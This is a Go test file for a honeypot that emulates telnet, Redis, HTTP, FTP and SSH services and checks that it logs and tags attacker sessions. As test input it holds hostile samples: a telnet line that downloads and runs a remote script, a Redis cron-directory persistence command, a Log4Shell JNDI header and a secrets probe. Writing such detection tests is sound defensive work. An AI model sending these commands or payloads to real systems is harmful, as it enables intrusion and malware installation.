package trap

import (
	"bufio"
	"context"
	"io"
	"net"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/betulaydurmuss/lurelab/internal/session"
)

type collector struct {
	mu   sync.Mutex
	done []session.Record
	cond chan struct{}
}

func (c *collector) sink(u Update) {
	if u.Type != "end" {
		return
	}
	c.mu.Lock()
	c.done = append(c.done, u.Session.Snapshot())
	c.mu.Unlock()
	c.cond <- struct{}{}
}

func (c *collector) wait(t *testing.T) session.Record {
	t.Helper()
	select {
	case <-c.cond:
	case <-time.After(5 * time.Second):
		t.Fatal("session never ended")
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	return c.done[len(c.done)-1]
}

func start(t *testing.T, proxy bool) (*Set, *collector) {
	t.Helper()
	col := &collector{cond: make(chan struct{}, 16)}
	opt := Defaults()
	opt.Idle = 2 * time.Second
	opt.ProxyProtocol = proxy
	var cfgs []Config
	for _, s := range Services() {
		cfgs = append(cfgs, Config{Name: s, Service: s, Addr: "127.0.0.1:0"})
	}
	ctx, cancel := context.WithCancel(context.Background())
	set, err := Start(ctx, cfgs, opt, col.sink)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { cancel(); set.Close() })
	return set, col
}

// talk dials a trap, optionally sends a PROXY header, then for each step
// waits for the expected text and sends the reply.
func talk(t *testing.T, addr, proxy string, steps ...[2]string) {
	t.Helper()
	c, err := net.Dial("tcp", addr)
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = c.Close() }()
	_ = c.SetDeadline(time.Now().Add(5 * time.Second))
	if proxy != "" {
		_, _ = io.WriteString(c, proxy)
	}
	r := bufio.NewReader(c)
	for _, s := range steps {
		if s[0] != "" {
			var seen strings.Builder
			for !strings.Contains(seen.String(), s[0]) {
				b, err := r.ReadByte()
				if err != nil {
					t.Fatalf("waiting for %q, got %q: %v", s[0], seen.String(), err)
				}
				seen.WriteByte(b)
			}
		}
		if s[1] != "" {
			_, _ = io.WriteString(c, s[1])
		}
	}
}

func TestTelnetShell(t *testing.T) {
	set, col := start(t, false)
	talk(t, set.Addrs()["telnet"], "",
		[2]string{"login: ", "admin\r\n"}, [2]string{"Password: ", "wrong\r\n"},
		[2]string{"login: ", "root\r\n"}, [2]string{"Password: ", "root\r\n"},
		[2]string{"# ", "uname -a\r\n"}, [2]string{"GNU/Linux", ""},
		[2]string{"# ", "cd /tmp; wget http://198.51.100.9/bot.sh; chmod +x bot.sh; ./bot.sh\r\n"},
		[2]string{"# ", "exit\r\n"}, [2]string{"logout", ""})
	r := col.wait(t)
	var logins, cmds int
	for _, e := range r.Events {
		switch e.Kind {
		case session.Login:
			logins++
		case session.Command:
			cmds++
		}
	}
	if logins != 2 || cmds != 3 || r.Source != "127.0.0.1" || r.End.IsZero() {
		t.Fatalf("logins %d cmds %d %+v", logins, cmds, r)
	}
	if r.Verdict.Severity != "high" || !slices.Contains(r.Verdict.Tags, "dropper") || !slices.Contains(r.Verdict.Tags, "foothold") {
		t.Fatalf("verdict %+v", r.Verdict)
	}
}

func TestRedisRESPAndProxy(t *testing.T) {
	set, col := start(t, true)
	talk(t, set.Addrs()["redis"], "PROXY TCP4 203.0.113.7 127.0.0.1 40001 6379\r\n",
		[2]string{"", "*1\r\n$4\r\nPING\r\n"}, [2]string{"+PONG", "*4\r\n$6\r\nCONFIG\r\n$3\r\nSET\r\n$3\r\ndir\r\n$16\r\n/var/spool/cron/\r\n"},
		[2]string{"+OK", "QUIT\r\n"}, [2]string{"+OK", ""})
	r := col.wait(t)
	if r.Source != "203.0.113.7" || r.Port != 40001 {
		t.Fatalf("proxy source not used: %s:%d", r.Source, r.Port)
	}
	if r.Verdict.Severity != "critical" || !slices.Contains(r.Verdict.Tags, "redis-cron") {
		t.Fatalf("verdict %+v", r.Verdict)
	}
}

func TestHTTPRequests(t *testing.T) {
	set, col := start(t, false)
	talk(t, set.Addrs()["http"], "",
		[2]string{"", "GET /.env HTTP/1.1\r\nHost: x\r\nUser-Agent: zgrab/0.x\r\n\r\n"}, [2]string{"404", ""},
		[2]string{"", "POST /login HTTP/1.1\r\nContent-Length: 19\r\nX-Api-Version: ${jndi:ldap://203.0.113.5/a}\r\n\r\nuser=admin&pass=123"},
		[2]string{"401", ""})
	r := col.wait(t)
	var reqs []session.Event
	for _, e := range r.Events {
		if e.Kind == session.Request {
			reqs = append(reqs, e)
		}
	}
	if len(reqs) != 2 || reqs[0].Agent != "zgrab/0.x" || !strings.Contains(reqs[1].Text, "user=admin") {
		t.Fatalf("requests %+v", reqs)
	}
	for _, tag := range []string{"secret-hunt", "scanner", "log4shell"} {
		if !slices.Contains(r.Verdict.Tags, tag) {
			t.Errorf("missing tag %s in %v", tag, r.Verdict.Tags)
		}
	}
}

func TestFTPAndSSH(t *testing.T) {
	set, col := start(t, false)
	talk(t, set.Addrs()["ftp"], "",
		[2]string{"220", "USER anonymous\r\n"}, [2]string{"331", "PASS a@b\r\n"}, [2]string{"230", "STOR x.sh\r\n"},
		[2]string{"425", "QUIT\r\n"}, [2]string{"221", ""})
	if r := col.wait(t); !slices.Contains(r.Verdict.Tags, "upload") {
		t.Fatalf("ftp %+v", r.Verdict)
	}
	talk(t, set.Addrs()["ssh"], "", [2]string{"SSH-2.0-OpenSSH_8.2p1", "SSH-2.0-libssh_0.9.6\r\n"})
	r := col.wait(t)
	if r.Events[1].Kind != session.ClientInfo || r.Events[1].Text != "SSH-2.0-libssh_0.9.6" || !slices.Contains(r.Verdict.Tags, "scanner") {
		t.Fatalf("ssh %+v", r)
	}
}

func TestLimits(t *testing.T) {
	col := &collector{cond: make(chan struct{}, 4)}
	opt := Defaults()
	opt.MaxBytes = 64
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	set, err := Start(ctx, []Config{{Name: "t", Service: "telnet", Addr: "127.0.0.1:0"}}, opt, col.sink)
	if err != nil {
		t.Fatal(err)
	}
	defer set.Close()
	c, err := net.Dial("tcp", set.Addrs()["t"])
	if err != nil {
		t.Fatal(err)
	}
	_, _ = io.WriteString(c, strings.Repeat("A", 500))
	r := col.wait(t)
	_ = c.Close()
	if r.Bytes > 64 {
		t.Fatalf("read past the limit: %d", r.Bytes)
	}
}

func TestConfigParsing(t *testing.T) {
	cs, err := ParseConfigs([]string{"telnet@127.0.0.1:2323", "web=http@127.0.0.1:8080"})
	if err != nil || len(cs) != 2 || cs[1].Name != "web" || cs[1].Service != "http" {
		t.Fatalf("%+v %v", cs, err)
	}
	for _, bad := range [][]string{{"nope@127.0.0.1:1"}, {"telnet"}, {"a=telnet@x:1", "a=ssh@x:2"}, {}} {
		if _, err := ParseConfigs(bad); err == nil {
			t.Errorf("%v accepted", bad)
		}
	}
	if CheckAddr("127.0.0.1:2323", false) != nil || CheckAddr("0.0.0.0:23", false) == nil || CheckAddr("0.0.0.0:23", true) != nil {
		t.Fatal("CheckAddr")
	}
	if printable("ab\xff\xfb\x01c\x00d") != "abcd" {
		t.Fatal(printable("ab\xff\xfb\x01c\x00d"))
	}
}
